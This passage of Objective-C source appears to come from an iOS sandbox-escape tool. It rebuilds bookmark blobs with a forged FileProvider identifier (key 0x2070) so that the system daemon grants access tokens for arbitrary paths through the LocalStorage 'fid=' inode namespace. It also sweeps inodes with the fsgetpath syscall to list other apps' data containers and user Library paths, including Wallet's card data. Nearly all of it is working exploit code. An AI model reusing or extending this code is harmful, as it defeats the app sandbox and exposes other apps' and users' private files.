        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

#pragma mark - bookmark serializer

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records (0x0601)
/// hold child offsets, so children are emitted first and the offsets rewritten.
static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Appends one record and returns its new offset (relative to hdr).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

#pragma mark - the FileProvider item identifier (bookmark key 0x2070)

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key is absent.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Resolve and report which URL came back - the whole point of the swap tests is WHICH
/// path the daemon hands back, not merely whether it succeeded.


/// Swap one `fp:` identifier's item component, keeping everything else - including the
/// 32-byte base64 prefix - byte for byte.


static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - fsgetpath

#include <sys/syscall.h>
#include <sys/mount.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

#pragma mark - inode sweep as a capability

static NSArray<NSDictionary *> *gSweep = nil;

static NSLock *SweepLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSArray<NSDictionary *> *SweepSnapshot(void) {
    NSLock *lock = SweepLock();
    [lock lock];
    NSArray<NSDictionary *> *snapshot = gSweep;
    [lock unlock];
    return snapshot;
}

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"hidden": @0, @"elapsed": @0,
                  @"categories": @[], @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    NSMutableArray<NSDictionary *> *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    // name -> @[total, hidden, NSMutableArray samples]
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    void (^bump)(NSString *, BOOL, NSString *) = ^(NSString *cat, BOOL isHidden, NSString *p) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, [NSMutableArray array], nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) {
            c[1] = @([c[1] unsignedLongLongValue] + 1);
            NSMutableArray *samples = c[2];
            if (samples.count < 8) [samples addObject:p];
        }
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) {
            cat = @"our own container";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) {
            cat = @"other apps' data containers";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"]) {
            cat = @"app groups";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"]) {
            cat = @"app extensions";
        } else if ([p hasPrefix:@"/private/var/mobile/Library/"]) {
            cat = @"user Library";
        } else if ([p hasPrefix:@"/private/var/mobile/Media/"]) {
            cat = @"user Media";
        } else {
            cat = @"other";
        }
        bump(cat, !accessible, p);

        [paths addObject:@{ @"ino": @(ino), @"path": p, @"accessible": @(accessible) }];
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1], @"samples": c[2] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %.2fs", tried, resolved, hidden, el);
    for (NSDictionary *c in catsOut)
        L(@"   %-32s total %@  hidden %@", [c[@"name"] UTF8String], c[@"total"], c[@"hidden"]);

    NSArray<NSDictionary *> *completed = [paths copy];
    NSLock *lock = SweepLock();
    [lock lock];
    gSweep = completed;
    [lock unlock];

    return @{ @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
              @"elapsed": @(el), @"categories": catsOut, @"paths": completed };
}

/// Extract the exact FileProvider identifiers from a bookmark's 0x2070 record.
static BOOL CarrierPartsFromBookmark(NSData *candidate, NSData **outBM,
                                     NSString **outBlob, NSString **outDomain) {
    if (!candidate.length) return NO;
    NSData *record = BMRecordFor(candidate, 0x2070, NULL);
    NSString *fpid = record ? [[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding] : nil;
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count < 4 || parts[1].length == 0 || parts[3].length == 0) return NO;
    if (outBM) *outBM = candidate;
    if (outBlob) *outBlob = parts[1];
    if (outDomain) *outDomain = parts[3];
    return YES;
}

/// Prefer an optional folder selected in Settings, but preserve the original
/// automatically-created iCloud Drive carrier as a fallback. Only successful
/// fallback bookmarks are cached; transient failures remain retryable.
static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain) {
    NSLock *selectedLock = CarrierBookmarkLock();
    [selectedLock lock];
    NSData *selectedBookmark = [gCarrierBookmark copy];
    [selectedLock unlock];

    if (CarrierPartsFromBookmark(selectedBookmark, outBM, outBlob, outDomain)) {
        return YES;
    }
    if (selectedBookmark.length) {
        HDBookmarkLog(@"selected folder bookmark has no valid FileProvider record; using automatic iCloud Drive fallback");
    }

    NSLock *automaticLock = AutomaticCarrierBookmarkLock();
    [automaticLock lock];
    if (gAutomaticCarrierBookmark.length && gAutomaticCarrierBlob.length && gAutomaticCarrierDomain.length) {
        if (outBM) *outBM = gAutomaticCarrierBookmark;
        if (outBlob) *outBlob = gAutomaticCarrierBlob;
        if (outDomain) *outDomain = gAutomaticCarrierDomain;
        [automaticLock unlock];
        return YES;
    }

    // Avoid repeated expensive attempts during a burst of failures, without
    // permanently caching a transient nil result as dispatch_once did. Start
    // the cooldown after the attempt: hd_grant may itself wait up to 8 seconds.
    NSTimeInterval now = [NSDate timeIntervalSinceReferenceDate];
    if (now < gAutomaticCarrierNextRetry) {
        [automaticLock unlock];
        return NO;
    }

    HDBookmarkLog(@"automatic iCloud Drive carrier lookup started");
    NSDictionary *directoryGrant = hd_grant(@"/private/var/mobile/Library/Mobile Documents");
    if (![directoryGrant[@"ok"] boolValue]) {
        NSString *detail = directoryGrant[@"detail"] ?: directoryGrant[@"error"] ?: directoryGrant[@"stage"] ?: @"grant failed";
        // Preserve the previous behavior: attempt bookmark creation even if
        // this diagnostic grant reported failure; the bookmark call may still
        // succeed with an already-available path.
        HDBookmarkLog(@"automatic carrier directory grant reported failure: %@; trying bookmark creation anyway", detail);
    }

    NSString *bookmarkError = nil;
    NSData *automaticBookmark = BookmarkFor(
        @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs", &bookmarkError
    );
    NSData *cachedBookmark = nil;
    NSString *cachedBlob = nil;
    NSString *cachedDomain = nil;
    if (CarrierPartsFromBookmark(automaticBookmark, &cachedBookmark, &cachedBlob, &cachedDomain)) {
        gAutomaticCarrierBookmark = cachedBookmark;
        gAutomaticCarrierBlob = cachedBlob;
        gAutomaticCarrierDomain = cachedDomain;
        gAutomaticCarrierNextRetry = 0;
        HDBookmarkLog(@"automatic iCloud Drive carrier bookmark acquired (%lu bytes)",
                      (unsigned long)cachedBookmark.length);
        if (outBM) *outBM = cachedBookmark;
        if (outBlob) *outBlob = cachedBlob;
        if (outDomain) *outDomain = cachedDomain;
        [automaticLock unlock];
        return YES;
    }

    // Keep a very short negative cache. A transient miss must not block every
    // other Hotd0g-backed feature for 15 seconds after one failed section read.
    gAutomaticCarrierNextRetry = [NSDate timeIntervalSinceReferenceDate] + 2.0;
    HDBookmarkLog(@"automatic iCloud Drive bookmark unavailable: %@; retrying after 2 seconds",
                  bookmarkError ?: @"bookmark has no valid FileProvider 0x2070 record");
    [automaticLock unlock];
    return NO;
}


static NSDictionary *ProbeProviderDomainTimeout(NSString *prov, NSString *domOverride,
                                                NSString *item, NSTimeInterval timeout) {
    NSData *bm; NSString *blob, *dom;
    if (!FPCarrier(&bm, &blob, &dom))
        return @{ @"provider": prov, @"state": @"error", @"error": @"no carrier bookmark" };
    // nil means "reuse the carrier domain"; an empty string is a real empty
    // domain and must serialize as `provider//item`. The old length check made
    // every intended empty-domain probe silently reuse CloudDocs' UUID.
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged)
        return @{ @"provider": prov, @"state": @"error", @"error": er ?: @"rebuild failed" };
    NSString *u = nil, *err = nil; NSData *sc = nil;
    if (!ResolveOnceTimeout(forged, &u, &sc, &err, timeout)) {
        // -2001 no such provider; -2014 invalid provider; -1005 answered without item.
        // Timeouts and unrelated errors are not evidence that a provider is absent.
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        NSString *state = registered ? @"registered" : absent ? @"absent" : @"error";
        return @{ @"provider": prov, @"state": state, @"error": err ?: @"?" };
    }
    ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    long entries = -1;
    DIR *d = opendir(real.fileSystemRepresentation);
    if (d) {
        entries = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
            entries++;
        }
        closedir(d);
    }
    return @{ @"provider": prov, @"state": @"granted", @"path": real, @"url": u ?: @"",
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"writable": @(access(real.fileSystemRepresentation, W_OK) == 0),
              @"entries": @(entries), @"item": item };
}

static NSDictionary *ProbeProviderDomain(NSString *prov, NSString *domOverride, NSString *item) {
    return ProbeProviderDomainTimeout(prov, domOverride, item, 8);
}

#pragma mark - granting by inode, and the whole-volume browser

/// path -> inode map built from a bounded low-inode fsgetpath pass. This keeps
/// common Library grants fast; ResolveInodeByWalk handles paths outside the map.
/// The published dictionary stays immutable and empty/failed passes are retryable.
static NSDictionary<NSString *, NSNumber *> *BuildInoMap(void) {
    NSLock *lock = InoMapLock();
    [lock lock];
    if (gInoOf.count) {
        NSDictionary *cached = gInoOf;
        [lock unlock];
        return cached;
    }

    NSTimeInterval now = [NSDate timeIntervalSinceReferenceDate];
    if (now < gInoMapNextRetry) {
        [lock unlock];
        return @{};
    }

    // Preserve an explicit diagnostic snapshot only if one was requested,
    // then build the bounded fsgetpath index used for inaccessible Library paths.
    // Normal parent-granted scans do not need this inode fallback.
    NSTimeInterval scanStartedAt = [NSDate timeIntervalSinceReferenceDate];
    NSMutableDictionary *m = [NSMutableDictionary dictionary];
    for (NSDictionary *entry in SweepSnapshot()) {
        NSString *path = entry[@"path"];
        id inode = entry[@"ino"];
        if (!path.length || ![inode isKindOfClass:[NSNumber class]]) continue;
        m[path] = inode;
        if ([path hasPrefix:@"/private"]) m[[path substringFromIndex:8]] = inode;
        else m[[@"/private" stringByAppendingString:path]] = inode;
    }

    // Deep paths not covered by this bounded map remain supported by
    // ResolveInodeByWalk below.
    struct statfs filesystem;
    if (statfs("/private/var/mobile", &filesystem) == 0) {
        fsid_t fsid = filesystem.f_fsid;
        char buffer[PATH_MAX];
        for (unsigned long long ino = 1; ino <= 65536; ino++) {
            long length = FsGetPath(buffer, sizeof(buffer), fsid, ino);
            if (length <= 0 || length >= (long)sizeof(buffer)) continue;
            buffer[length] = '\0';

            NSString *rawPath = [NSString stringWithUTF8String:buffer];
            if (!rawPath.length) continue;

            NSString *path = NormalizedPrivatePath(rawPath);
            NSNumber *number = @(ino);
            m[path] = number;

            // fsgetpath returns /private/var/...; support callers that use /var/...
            if ([path hasPrefix:@"/private"]) {
                m[[path substringFromIndex:8]] = number;
            } else {
                m[[@"/private" stringByAppendingString:path]] = number;
            }
        }
    }

    if (m.count) {
        gInoOf = [m copy];
        gInoMapNextRetry = 0;
        L(@"inode map: %lu paths (bounded 65536-inode fallback, %.3fs)",
          (unsigned long)gInoOf.count,
          [NSDate timeIntervalSinceReferenceDate] - scanStartedAt);
    } else {
        // Keep transient failures retryable without making every caller repeat
        // the same failed scan while the filesystem is unavailable.
        gInoMapNextRetry = [NSDate timeIntervalSinceReferenceDate] + 15.0;
        L(@"inode map: bounded fallback returned no paths after %.3fs; retrying after 15 seconds",
          [NSDate timeIntervalSinceReferenceDate] - scanStartedAt);
    }

    NSDictionary *result = gInoOf ?: @{};
    [lock unlock];
    return result;
}

/// Grant a path through the LocalStorage provider's `fid=<inode>` item namespace rather
/// than through a path bookmark. Works on paths that cannot be stat'd, which is the whole
/// point: those cannot be bookmarked by path at all.
static unsigned long long ResolveInodeByWalk(NSString *path);

static NSDictionary *HDAlreadyAccessibleReply(NSString *path) {
    const char *filePath = path.fileSystemRepresentation;
    if (!filePath) return nil;

    // Directories need search permission; regular files only need read access.
    // Requiring X_OK for every file defeats parent-granted access and
    // causes each readable image/config file to fall back into the XPC path.
    struct stat info;
    if (stat(filePath, &info) != 0) return nil;
    int requiredMode = R_OK | (S_ISDIR(info.st_mode) ? X_OK : 0);
    if (access(filePath, requiredMode) != 0) return nil;

    BOOL writable = access(filePath, W_OK) == 0;
    return @{ @"ok": @YES, @"path": path, @"resolved": path, @"url": path,
              @"writable": @(writable), @"stage": @"done",
              @"detail": @"already accessible through parent grant" };
}

NSDictionary *hd_fid_grant(NSString *path) {
    if (!path.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);

    // The access grant covers the parent directory and then uses normal filesystem access.
    // Honour that same fast path before building the inode map or entering XPC.
    NSDictionary *alreadyAccessible = HDAlreadyAccessibleReply(canonical);
    if (alreadyAccessible) return alreadyAccessible;

    // A direct lstat is cheaper than enumerating 65,536 inode candidates.
    // The bounded map is only needed for paths that cannot be stat'd normally.
    NSNumber *ino = nil;
    struct stat directInfo;
    if (lstat(canonical.fileSystemRepresentation, &directInfo) == 0) {
        ino = @(directInfo.st_ino);
    }
    NSDictionary<NSString *, NSNumber *> *map = nil;
    if (!ino) {
        map = BuildInoMap();
        ino = map[canonical] ?: map[path];
    }

    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    if (!VerifiedProxy()) hd_connect();
    if (!ino) {
        unsigned long long walked = ResolveInodeByWalk(canonical);
        if (walked) ino = @(walked);
    }
    if (!ino)
        return @{ @"ok": @NO, @"path": canonical, @"stage": @"no-inode",
                  @"detail": @"the bounded inode map and parent walk could not resolve this path" };
    NSDictionary *r = ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                                          [NSString stringWithFormat:@"fid=%@", ino]);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    return @{ @"ok": @(ok), @"path": canonical, @"ino": ino,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"writable": r[@"writable"] ?: @NO,
              @"entries": r[@"entries"] ?: @(-1),
              @"stage": ok ? @"done" : @"refused", @"detail": r[@"error"] ?: @"" };

    } @finally {
        [transportLock unlock];
    }
}

/// Grant one inode through the LocalStorage fid= namespace. On success the scope is
/// consumed inside ProbeProviderDomain, so the path is openable process-wide afterwards.
static NSDictionary *GrantFidTimeout(unsigned long long ino, NSTimeInterval timeout) {
    return ProbeProviderDomainTimeout(@"com.apple.FileProvider.LocalStorage", @"",
                                      [NSString stringWithFormat:@"fid=%llu", ino], timeout);
}

static NSDictionary *GrantFid(unsigned long long ino) {
    return GrantFidTimeout(ino, 8);
}

static unsigned long long ResolveInodeByWalk(NSString *path) {
    // Keep deep-path support, but do not allow hundreds of failed bootstrap
    // grants (each an XPC resolve) to stall a caller indefinitely.
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:20.0];
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *known = map[path];
    if (known) return known.unsignedLongLongValue;

    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    NSString *anchor = nil; unsigned long long anchorIno = 0; NSUInteger anchorIdx = 0;

    // Deepest ancestor already in the bounded inode map.
    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:
                       [comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = map[a];
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    // Bootstrap from the Data-volume home if nothing above the leaf was mapped.
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path isEqualToString:boot] && ![path hasPrefix:[boot stringByAppendingString:@"/"]]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSTimeInterval remaining = [deadline timeIntervalSinceNow];
                if (remaining <= 0) break;
                NSDictionary *r = GrantFidTimeout(i, MIN(2.5, remaining));
                if ([r[@"state"] isEqualToString:@"granted"] && [r[@"path"] isEqualToString:boot]) {
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count; break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) {
        L(@"inode parent-walk: no mapped/bootstrap anchor for %@", path);
        return 0;
    }

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSTimeInterval remaining = [deadline timeIntervalSinceNow];
        if (remaining <= 0) {
            L(@"inode parent-walk timed out resolving %@", path);
            return 0;
        }
        NSString *want = comps[i];
        NSDictionary *grant = GrantFidTimeout(curIno, MIN(2.5, remaining));
        if (![grant[@"state"] isEqualToString:@"granted"]) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
        // Deliberately not caching into gInoOf: after BuildInoMap publishes it, the map is
        // read concurrently by hd_fid_grant on other tasks, and writing it
        // here would be a mutation-during-read abort. Re-walking a shared parent is cheap.
    }
    return curIno;
}


#pragma mark - bookmark diagnostics

/// Helper: collect every TOC key and its record bytes from a bookmark.
#pragma mark - Hotd0g file access (AirBeep writer)

/// AirBeep's writer selects the LocalStorage fid route for paths below
/// /var/mobile/Library. Keep that behavior here so Wallet's Cards tree does not
/// depend on an ordinary path bookmark being visible to this process.
NSDictionary *hd_grant_path(NSString *path) {
    if (!path.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    NSDictionary *alreadyAccessible = HDAlreadyAccessibleReply(canonical);
    if (alreadyAccessible) return alreadyAccessible;
    if ([canonical isEqualToString:@"/private/var/mobile/Library"] ||
        [canonical hasPrefix:@"/private/var/mobile/Library/"]) {
        // hd_fid_grant builds its bounded inode map before taking the shared
        // XPC lock. Do not wrap it in an outer lock or perform a duplicate
        // connection probe here.
        return hd_fid_grant(canonical);
    }

    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {
        NSDictionary *connection = hd_connect();
        if (![connection[@"ok"] boolValue]) {
            return @{ @"ok": @NO, @"stage": @"connect",
                      @"detail": connection[@"error"] ?: @"the Hotd0g XPC connection failed" };
        }
        return hd_grant(canonical);
    } @finally {
        [transportLock unlock];
    }
}

static NSString *HDWriterErrnoDetail(int code) {
    return [NSString stringWithFormat:@"%s (errno %d)", strerror(code), code];
}

static NSLock *HDGrantedLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSMutableSet<NSString *> *gHDGranted = nil;

static BOOL HDIsGranted(NSString *directory) {
    NSLock *lock = HDGrantedLock();
    [lock lock];
    if (!gHDGranted) gHDGranted = [NSMutableSet set];
    BOOL granted = [gHDGranted containsObject:directory];
    [lock unlock];
    return granted;
}

static void HDMarkGranted(NSString *directory, BOOL granted) {
    NSLock *lock = HDGrantedLock();
    [lock lock];
    if (!gHDGranted) gHDGranted = [NSMutableSet set];
    if (granted) [gHDGranted addObject:directory];
    else [gHDGranted removeObject:directory];
    [lock unlock];
}

static BOOL HDDirectoryAccessible(NSString *directory, BOOL requireWrite) {
    const char *path = directory.fileSystemRepresentation;
    if (!path) return NO;
    int mode = R_OK | X_OK;
    if (requireWrite) mode |= W_OK;
    return access(path, mode) == 0;
}

/// Warm the bounded FID lookup before any caller takes HDTransportLock.
/// hd_fid_grant builds this map without XPC; letting the first build happen
/// inside a file operation's transport lock would block every other Hotd0g user.
static void HDWarmInodeMapForFilePath(NSString *path) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSString *libraryRoot = @"/private/var/mobile/Library";
    if (![directory isEqualToString:libraryRoot] &&
        ![directory hasPrefix:[libraryRoot stringByAppendingString:@"/"]]) return;
    if (access(directory.fileSystemRepresentation, R_OK | X_OK) == 0) return;
    struct stat info;
    if (lstat(directory.fileSystemRepresentation, &info) == 0) return;
    (void)BuildInoMap();
}

static NSDictionary *HDEnsureGranted(NSString *directory, BOOL requireWrite) {
    // Do not serialize ordinary file access behind the process-wide XPC lock.
    if (HDIsGranted(directory) && HDDirectoryAccessible(directory, requireWrite)) {
        return @{ @"ok": @YES, @"stage": @"done", @"detail": @"already granted" };
    }
